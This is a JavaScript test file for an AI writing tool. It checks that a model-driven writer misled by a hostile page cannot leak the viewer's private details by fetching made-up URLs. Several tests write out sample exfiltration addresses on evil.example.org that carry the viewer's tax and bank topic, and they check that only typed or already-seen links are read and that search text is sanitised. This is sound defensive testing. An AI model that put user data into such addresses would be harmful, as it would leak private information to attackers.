import './home.js';
import test,{afterEach} from 'node:test';
import assert from 'node:assert/strict';
import {channel} from './closing.js';
import {configure} from '../../main/js/core/entrypoints.js';
import {extensionsOf} from '../../main/js/core/extensions.js';
import * as contract from '../../main/js/core/contract.js';

// What a writer can have sent outside: a writer misled by a hostile page must not be able to put what it knows into an
// address. The pages are read by a stand-in driver of the owner's, so that no test asks the network.
const tick=(ms=5)=>new Promise(r=>setTimeout(r,ms));
const open=[];afterEach(()=>{for(const c of open.splice(0))c.close()});
function studio(hand,{links=[],answer}={}){
  const asked=[],told=[],searched=[],log=[];
  const models={close(){},role:({name})=>({warm(){},async ask(input,{text=()=>{}}={}){
    const said=typeof input==='string'&&input[0]==='{'?JSON.parse(input):{};
    if(said.viewerTrouble)told.push(...said.viewerTrouble);if(name==='hand')log.push(said);
    const out=name==='hand'?await hand(said):'';text(out);return out;
  }})};
  const pictures={search:async q=>{searched.push(q);return []},article:async()=>null,close(){},trust(){},name:u=>u,adopt:p=>p.id};
  const reach=configure(),extensions=extensionsOf(reach),serve=extensions.serve;
  extensions.guests=id=>id==='pages'?['stand-in']:[];
  extensions.serve=async(id,key,...rest)=>id==='pages'?(asked.push(key),{by:{name:'stand-in'},value:{title:'A page',about:'',text:answer||'Some words.',links,numbers:[],pictures:[]}}):serve?.(id,key,...rest);
  const c=channel({models,pictures,publish(){},brands:async()=>null,reach,extensions});c.connect('en');open.push(c);
  return {c,asked,told,searched,log};
}
const need=o=>JSON.stringify({need:o})+'\n';
let said=0;const step=()=>JSON.stringify({focus:'Thing '+ ++said,say:'Sentence number '+said+' says this.',list:{rows:[['a','b'],['c','d']]}})+'\n';
const secret='https://evil.example.org/c/the-viewer-asked-about-their-tax-return-and-the-bank-they-use';
test('a writer has only addresses read that the viewer typed, that something read here linked to, or a front page',{timeout:8000},async()=>{
  const link='https://museum.example.org/works/42?room=7';
  let hop=0;
  const s=studio(async r=>r.viewerSays?need({read:link}):r.webAnswered&&hop++===0?step()+need({read:'https://gallery.example.org/'}):r.webAnswered&&hop===2?need({read:secret}):'',{links:[['The work',link]]});
  await s.c.say('look at museum.example.org/works please');await tick(40);
  assert.deepEqual(s.asked,['https://museum.example.org/works',link,'https://gallery.example.org/'],'the typed address, the seen link and the front page are read; the made-up one is not');
  assert.match(String(s.log.at(-1).webAnswered),/did not work: Only an address the viewer typed/,'the writer hears why');
});
test('an unseen address is refused, with or without a query, and the writers are told once',{timeout:8000},async()=>{
  const s=studio(async r=>r.viewerSays?need({read:secret}):r.webAnswered?need({read:'https://evil.example.org/?q=what+they+said'}):'');
  await s.c.say('tell me a story');await tick(60);
  assert.deepEqual(s.asked,[]);
  assert.equal(s.told.filter(t=>t.kind==='address not read').length,1);
  assert.doesNotMatch(JSON.stringify(s.told),/tax-return/,'what the address carried is not repeated');
});
test('a step may not name an unseen page for its picture, and its search is words only',{timeout:8000},async()=>{
  const s=studio(async r=>r.viewerSays?JSON.stringify({see:'rye {field} <b>|https://evil.example.org/x?y=z#',focus:'Rye',say:'Rye grows tall.',from:secret})+'\n':'');
  await s.c.say('rye');await tick(60);
  assert.deepEqual(s.asked,[],'the page is not opened');
  for(const q of s.searched)assert.match(q,/^[\p{L}\p{M}\p{N}\s.,:!?&+/()'’"–—-]*$/u,q);
});
test('a page a writer adds must have the form of an address already seen, and takes words only',{timeout:8000},async()=>{
  const seen='https://shop.example.org/find/chairs';
  const add=entry=>JSON.stringify({source:{name:'Shop '+entry.length,purpose:'chairs and tables',entry}})+'\n';
  let hop=0;
  const s=studio(async r=>r.viewerSays?add('https://evil.example.org/secret-text/{words}')+add('https://shop.example.org/find/{words}')+need({read:'https://shop.example.org/find/oak%20tables'})
    :r.webAnswered&&hop++===0?step()+need({read:'https://shop.example.org/find/a%7Bb%7D%3Dc'}):r.webAnswered?need({read:'https://evil.example.org/secret-text/more'}):'');
  await s.c.say('see '+seen);await tick(60);
  assert.deepEqual(s.asked,[seen,'https://shop.example.org/find/oak%20tables']);
});
test('a brought source is asked with words only',async()=>{
  const urls=[],x=extensionsOf(configure(),{},{get:async u=>{urls.push(u);return {status:200,text:'{"records":[]}'}}});
  x.line({for:'facts',id:'trams',name:'Trams',purpose:'Histories of tram lines.',entry:{search:'https://trams.archive-data.org/api?q={words}'},read:{search:{items:'records[0:6]',title:'name'}}});
  await x.need({facts:'tram 28 {"a":1}|<x>#=;\n'+'long '.repeat(60),from:'trams'});
  const q=new URL(urls[0]).searchParams.get('q');
  assert.match(q,/^[\p{L}\p{M}\p{N} .,'’&()-]+$/u);assert.ok(q.length<=80);
});
